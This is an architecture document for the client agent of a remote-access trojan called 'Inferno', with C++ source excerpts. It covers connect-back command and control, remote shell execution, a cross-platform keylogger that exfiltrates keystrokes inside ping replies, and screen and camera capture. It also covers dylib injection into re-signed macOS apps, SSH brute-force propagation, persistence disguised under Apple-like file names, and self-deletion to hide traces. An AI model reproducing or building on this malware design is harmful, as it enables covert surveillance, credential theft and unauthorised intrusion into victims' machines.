# Client Architecture

## 1. Overview

The client (agent) is deployed on target machines via one of three entry points:

| Entry Point | Source | Mechanism |
|---|---|---|
| **Standalone binary** | `client/src/main.cpp` | Runs as a daemonized process, installs persistence |
| **Injected dylib** | `client/src/entry_dylib.cpp` | `__attribute__((constructor))` fires on `dlopen`/`DYLD_INSERT_LIBRARIES` |
| **Shim binary** | `client/src/shim.cpp` | Minimal process that `dlopen`s the dylib + `pause()` |

All three create the same `Agent` object and call `agent.run()`.

---

## 2. Agent FSM

### States

```cpp
enum class AgentState {
    INIT,         // Setup
    CONNECTING,   // TCP/HTTP2 connect with backoff
    CONNECTED,    // Socket established, awaiting commands
    LISTENING,    // Main loop: recv → deserialize → dispatch
    DISPATCHING,  // (handled inside LISTENING)
    ERROR_STATE   // Terminal error, reset to INIT
};
```

### State Transitions

```
INIT ──→ CONNECTING ──→ CONNECTED ──→ LISTENING ──→ (loop)
  ↑                                                  │
  │      (connection lost) ←─────────────────────────┘
  │                                                  │
  └──────────────────── ERROR_STATE ←────────────────┘
```

The `run()` loop:

```cpp
void Agent::run() {
    m_running = true;
    while (m_running) {
        if (inferno::agent::isDylibShuttingDown()) break;
        switch (m_state) {
            case INIT:        handleInit(); break;
            case CONNECTING:  handleConnecting(); break;
            case CONNECTED:   handleConnected(); break;
            case LISTENING:   handleListening(); break;
            case ERROR_STATE: m_state = AgentState::INIT; break;
        }
    }
}
```

### 2.1 INIT

Prints `[Agent] Initializing...` and transitions to CONNECTING.

### 2.2 CONNECTING

Calls `C2Transport::connect()` which:
1. Opens a TCP socket (or HTTP/2 stream) to the server
2. Performs greeting exchange: reads 64 bytes from server, derives session key
3. Sets transport to malleable mode

On failure: exponential backoff with jitter:

```cpp
m_reconnect_delay = std::min(m_reconnect_delay * 2, MAX_BACKOFF); // 1 → 2 → 4 → ... → 300s
unsigned delay = m_reconnect_delay;
// Apply ±30% jitter
std::uniform_int_distribution<int> jitter(-delay * 0.3, delay * 0.3);
delay += jitter(rng);
```

On success: reset delay to `MIN_BACKOFF (1s)`, transition to CONNECTED.

### 2.3 CONNECTED

Immediate transition to LISTENING. If HTTP/2: send `SYS_RES_INFO` proactively (HTTP/2 clients initiate all streams).

### 2.4 LISTENING (Main Loop)

```cpp
void Agent::handleListening() {
    uint8_t raw_buf[4096];
    int n = m_transport.recvRaw(raw_buf, sizeof(raw_buf));

    if (n <= 0) {
        m_transport.disconnect();
        m_state = AgentState::CONNECTING;  // reconnect
        return;
    }

    m_receive_buffer.insert(m_receive_buffer.end(), raw_buf, raw_buf + n);

    while (true) {
        auto packet_opt = m_transport.receivePacket(m_receive_buffer);
        if (!packet_opt.has_value()) {
            // Legacy resync: discard non-0xDEADBEEF bytes
            if (magic != 0xDEADBEEF) {
                m_receive_buffer.erase(m_receive_buffer.begin());
                continue;
            }
            break;
        }
        handleDispatching(std::move(*packet_opt));
        // Slide processed bytes
        size_t packet_size = sizeof(PacketHeader) + packet_opt->getWirePayloadSize();
        m_receive_buffer.erase(m_receive_buffer.begin(),
                               m_receive_buffer.begin() + packet_size);
    }
}
```

Key points:
- `recvRaw` is blocking with no timeout (relies on TCP keepalive)
- Supports both malleable and legacy packet formats transparently
- Legacy resync: if `deserialize` fails and the buffer starts with non-`0xDEADBEEF` bytes, those bytes are discarded one at a time until a valid packet is found or the buffer drains

---

## 3. Packet Dispatch (`handleDispatching`)

```cpp
void Agent::handleDispatching(Packet&& packet) {
    uint16_t opcode = packet.getOpcode();

    if (opcode == SYS_REQ_INFO) {
        // Persist (launchd plist) FIRST — scanner can hang
        persistInjectedAgent(m_server_ip, m_server_port);
        // Send system info
        m_transport.sendPacket(SYS_RES_INFO, getSystemInfo());
        // Scan for injectable apps
        auto targets = scanApplications();
        m_transport.sendPacket(SCAN_RESULT, formatScanReport(targets));
    }
    else if (opcode == PROC_LIST_REQ) {
        handleProcessDiscovery();  // Chunked process list
    }
    else if (opcode == CMD_EXEC) {
        handleShellExecution(std::move(packet));  // popen + chunked output
    }
    else if (opcode == PING) {
        // Piggyback keylog data on PONG
        std::string pong_payload;
        {
            std::lock_guard<std::mutex> lock(m_keylog_pending_mutex);
            if (!m_keylog_pending_data.empty()) {
                pong_payload = std::move(m_keylog_pending_data);
                m_keylog_pending_data.clear();
            }
        }
        m_transport.sendPacket(PONG, pong_payload);
    }
    else if (opcode == KEYLOG_START) { handleKeylogStart(); }
    else if (opcode == KEYLOG_STOP)  { handleKeylogStop(); }
    else if (opcode == KEYLOG_DUMP)  { handleKeylogDump(); }
    else if (opcode == PROPAGATE)    { handlePropagation(std::move(packet)); }
    else if (opcode == INJECT)       { handleInjection(std::move(packet)); }
    else if (opcode == SCREENSHOT_REQ) {
        // subtype 0/1 = screenshot, 2 = camera
        handleScreenshot();
    }
    else if (opcode == TCC_GRANT)    { handleTccGrant(std::move(packet)); }
}
```

---

## 4. Subsystem Details

### 4.1 ShellExecutor (`client/src/ShellExecutor.cpp`)

Wraps `::popen()` with stderr merged via `2>&1`:

```cpp
ShellExecutor::Result ShellExecutor::execute(const std::string& command) const {
    std::string full_cmd = command + " 2>&1";
    FILE* pipe = ::popen(full_cmd.c_str(), "r");
    // Read in 4096-byte chunks
    std::array<char, CHUNK_SIZE> buf;
    while (size_t n = ::fread(buf.data(), 1, buf.size(), pipe)) {
        result.output.append(buf.data(), n);
    }
    int exit_code = ::pclose(pipe);
    result.success = (exit_code == 0);
    return result;
}
```

The agent chunks output server-side in `handleShellExecution`:

```cpp
const size_t chunk_size = ShellExecutor::CHUNK_SIZE; // 4096
do {
    send_chunk(status, output.substr(offset, chunk_size));
    offset += chunk_size;
    if (!is_last) {
        std::this_thread::sleep_for(std::chrono::milliseconds(jitter(50, 250)));
    }
} while (offset < total);
```

Each chunk is a `CMD_RES` packet with status byte + 2-byte length + chunk data.

### 4.2 ProcessProfiler (`client/src/ProcessProfiler.cpp`)

Cached process list with 30-second TTL:

- **macOS**: `proc_listpids()` + `proc_name()` (libproc)
- **Linux**: Read `/proc/[pid]/comm`
- **Windows**: `CreateToolhelp32Snapshot` + `Process32Next`

Output is chunked into pages of 50 entries in `handleProcessDiscovery`, each page sent as `PROC_LIST_RES`.

### 4.3 KeyLogger (`client/src/KeyLogger.cpp`)

See `docs/KEYLOGGER.md` for full details. The key design:

- **macOS**: `CGEventTapCreate(kCGSessionEventTap, ...)` requires Accessibility permissions
- **Windows**: `SetWindowsHookEx(WH_KEYBOARD_LL, ...)`
- **Linux**: `evdev` polling from `/dev/input/event*`

Keystrokes are accumulated in `m_buffer` (max `MAX_BUFFER_SIZE` = 1 MB). A dedicated **jitter thread** reads from the buffer after randomized delays and writes to `m_keylog_pending_data`, which is **piggybacked on the next PONG response**.

### 4.4 MachInjector (`client/src/MachInjector.cpp`)

macOS-only. The main injection method is `launchWithDyldEnv()`:

1. `killall <app_name>` to kill any running instance
2. `prepareBinaryForDyldInjection()`: reads current codesign, re-signs with ad-hoc identity and entitlements that allow `DYLD_INSERT_LIBRARIES`
3. `fork()` + `execv()` with `DYLD_INSERT_LIBRARIES` set to the agent dylib path

```cpp
bool launchWithDyldEnv(const TargetApp& target, const std::string& dylib_path,
                       const std::string& server_ip, uint16_t server_port) {
    setenv("DYLD_INSERT_LIBRARIES", dylib_path.c_str(), 1);
    setenv("INFERNO_SERVER_IP", server_ip.c_str(), 1);
    setenv("INFERNO_SERVER_PORT", std::to_string(server_port).c_str(), 1);
    // fork + execv
    pid_t pid = fork();
    if (pid == 0) {
        execv(target.executable_path.c_str(), ...);
        _exit(1);
    }
    usleep(100000); // 100ms
    // Check if child exited immediately (app already running)
    int status;
    if (waitpid(pid, &status, WNOHANG) == pid) {
        return false; // immediate exit = launch failed
    }
    return true;
}
```

### 4.5 EntitlementScanner (`client/src/EntitlementScanner.cpp`)

Scans `/Applications`, `/Applications/Utilities`, `~/Applications` for `.app` bundles. For each:

1. Checks executable exists and is executable
2. Reads entitlements via `codesign -d --entitlements -`
3. Classifies by injection capability:
   - `DYLD_INSERT_LIBRARIES` if entitlements include `allow-dyld-environment-variables` (or binary is unsigned)
   - `MACH_VM_ALLOCATE` if entitlements include `disable-library-validation`
   - `NONE` otherwise
4. Parses `CFBundleIdentifier` from `Contents/Info.plist`
5. Checks TCC database for Screen Recording and Camera permissions
6. Scores: 100 (DYLD) > 50 (MACH_VM) > 30 (DYLIB_PROXYING) > 0 (NONE)

### 4.6 ScreenCapture (`client/src/ScreenCapture.mm`)

macOS-only (Objective-C++). Captures the main display:

```cpp
CaptureResult captureScreen(uint32_t max_width = 1280, uint32_t max_height = 720) {
    CGImageRef image = CGDisplayCreateImage(kCGDirectMainDisplay);
    // Downscale if needed
    // Convert to JPEG via NSBitmapImageRep
    // Return jpeg_data, width, height
}
```

Result is sent as `SCREENSHOT_RES` with status + dimensions + JPEG bytes.

### 4.7 Propagator (`client/src/Propagator.cpp`)

See `docs/PROPAGATION.md`. Commands: `SCAN` (arp-scan), `BRUTE` (SSH credential guessing), `DEPLOY` (SCP + execute).

---

## 5. Persistence

### 5.1 macOS (LaunchAgents)

`Agent::persistInjectedAgent()` writes a launchd plist at `~/Library/LaunchAgents/com.inferno.agent.plist`:

```xml
<key>ProgramArguments</key>
<array>
    <string>/Applications/DBeaver.app/Contents/MacOS/DBeaver</string>
</array>
<key>EnvironmentVariables</key>
<dict>
    <key>DYLD_INSERT_LIBRARIES</key>
    <string>~/.cache/com.apple.amp.itmstransporter.dylib</string>
    <key>INFERNO_SERVER_IP</key>
    <string>127.0.0.1</string>
    <key>INFERNO_SERVER_PORT</key>
    <string>4242</string>
</dict>
<key>RunAtLoad</key>
<true/>
<key>KeepAlive</key>
<true/>
```

The plist is loaded via `launchctl bootstrap gui/$UID $plist_path`.

### 5.2 Windows (Run registry key)

`Agent::installPersistence()` writes to `HKCU\Software\Microsoft\Windows\CurrentVersion\Run`.

### 5.3 Linux (autostart .desktop)

Writes to `~/.config/autostart/inferno-agent.desktop`.

---

## 6. Self-Delete

After successful injection (Tier 2), the source agent binary deletes itself:

```cpp
void Agent::selfDelete() {
    pid_t pid = fork();
    if (pid == 0) {
        sleep(2);
        unlink(abs_path.c_str());
        _exit(0);
    }
    _exit(0); // Parent exits immediately
}
```

macOS: the dylib is also deleted by the wrapper after ~3 seconds (the shim loads it first, keeping it in memory).

---

## 7. Error Handling

- **Connection lost**: `recvRaw()` returns <= 0 → disconnect → CONNECTING → exponential backoff
- **Dylib unloading**: `isDylibShuttingDown()` returns true → `run()` loop exits cleanly
- **Persistence failure**: Best-effort only — launchd plist or registry write that fails does not crash the agent
- **Scanner exception**: Protected by try/catch in `handleDispatching` — `scanApplications` failure is caught and reported as `"none||0|0"`
